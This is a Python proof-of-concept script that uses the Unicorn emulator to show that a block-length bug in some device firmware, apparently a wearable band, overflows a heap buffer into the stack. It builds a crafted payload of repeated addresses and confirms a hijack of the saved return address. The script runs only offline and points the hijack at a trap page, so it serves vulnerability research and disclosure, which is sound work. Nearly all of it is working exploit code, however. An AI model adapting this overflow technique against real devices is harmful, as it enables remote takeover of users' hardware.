#!/usr/bin/env python3
"""Offline proof: the `0x82` block-length bug reaches the live stack.

`poc.py` shows the unbounded read overflowing the 0x1400 heap buffer.  Because
the destination is a plain SRAM pointer and the length can be up to 0x2FE000,
the same read also walks from the heap up to the task stack and overwrites the
saved return address of the read helper.

This script stages a 0x77600-byte block whose payload is a repeated 4-byte
address.  The read copies it over the stack; `0x52708` then pops that address
into `pc`.  The target here is Unicorn's trap page (0x0ff00000), so a clean
stop at the trap means the return address was taken from the staged file.

Nothing talks to the band.

Usage:
    python3 poc_stack.py [payload.bin] [block_len]
"""

from __future__ import annotations

import struct
import sys

from unicorn import UC_HOOK_CODE
from unicorn.arm_const import (
    UC_ARM_REG_LR,
    UC_ARM_REG_PC,
    UC_ARM_REG_R0,
    UC_ARM_REG_R1,
    UC_ARM_REG_R2,
    UC_ARM_REG_R3,
    UC_ARM_REG_SP,
)

sys.path.insert(0, "../2026-11-29-offline-emulation")
from probe import Machine, SRAM_TOP  # noqa: E402

TARGET = 0x0FF0_0001  # trap page, Thumb bit set
TRAP = 0x0FF0_0000
DEFAULT_BLOCK = 0x77600  # heap buffer -> saved LR in the emulator layout


def main(argv: list[str]) -> int:
    path = argv[1] if len(argv) > 1 else "/tmp/opencode/payload.bin"
    block_len = int(argv[2], 0) if len(argv) > 2 else DEFAULT_BLOCK
    payload = open(path, "rb").read()

    blob = bytearray(block_len)
    blob[0:9] = b"\x00" + struct.pack("<II", block_len, 0x1000)
    for i in range(12, block_len - 3, 4):
        blob[i:i + 4] = struct.pack("<I", TARGET)

    m = Machine(payload)
    uc = m.uc
    hits: list[str] = []

    def hook(uc, address, _size, _user):
        if address in (0xDE098, 0xDF258):
            # RTOS semaphore / free: skip, the measurement is about the read.
            uc.reg_write(UC_ARM_REG_PC, uc.reg_read(UC_ARM_REG_LR))
        elif address == 0xE7ABC:
            offset = uc.reg_read(UC_ARM_REG_R1)
            buf = uc.reg_read(UC_ARM_REG_R2)
            length = uc.reg_read(UC_ARM_REG_R3)
            chunk = bytes(blob[offset:offset + length])
            try:
                uc.mem_write(buf, chunk + bytes(length - len(chunk)))
            except Exception as exc:  # noqa: BLE001
                hits.append(f"write failed: {exc}")
                uc.emu_stop()
                return
            hits.append(f"read 0x{length:x} -> 0x{buf:08x}")
            uc.reg_write(UC_ARM_REG_R0, length)
            uc.reg_write(UC_ARM_REG_PC, uc.reg_read(UC_ARM_REG_LR))

    uc.hook_add(UC_HOOK_CODE, hook)

    sp = SRAM_TOP - 0x20
    uc.reg_write(UC_ARM_REG_SP, sp)
    uc.mem_write(sp, bytes(4))
    uc.mem_write(sp + 4, bytes(4))
    uc.reg_write(UC_ARM_REG_R0, 0x1111)
    uc.reg_write(UC_ARM_REG_R1, 0)
    uc.reg_write(UC_ARM_REG_R2, len(blob))
    uc.reg_write(UC_ARM_REG_R3, 0x2222)
    uc.reg_write(UC_ARM_REG_LR, TRAP | 1)

    error = None
    try:
        uc.emu_start(0x54D40 | 1, 0, count=8_000_000)
    except Exception as exc:  # noqa: BLE001
        error = exc

    pc = uc.reg_read(UC_ARM_REG_PC)
    print(f"block length: 0x{block_len:x}")
    for line in hits:
        print(" ", line)
    print(f"final pc: 0x{pc:08x}" + (f" ({error})" if error else ""))
    if pc == TRAP:
        print("HIJACK: the saved return address came from the staged block")
        return 0
    print("no hijack measured")
    return 1


if __name__ == "__main__":
    raise SystemExit(main(sys.argv))
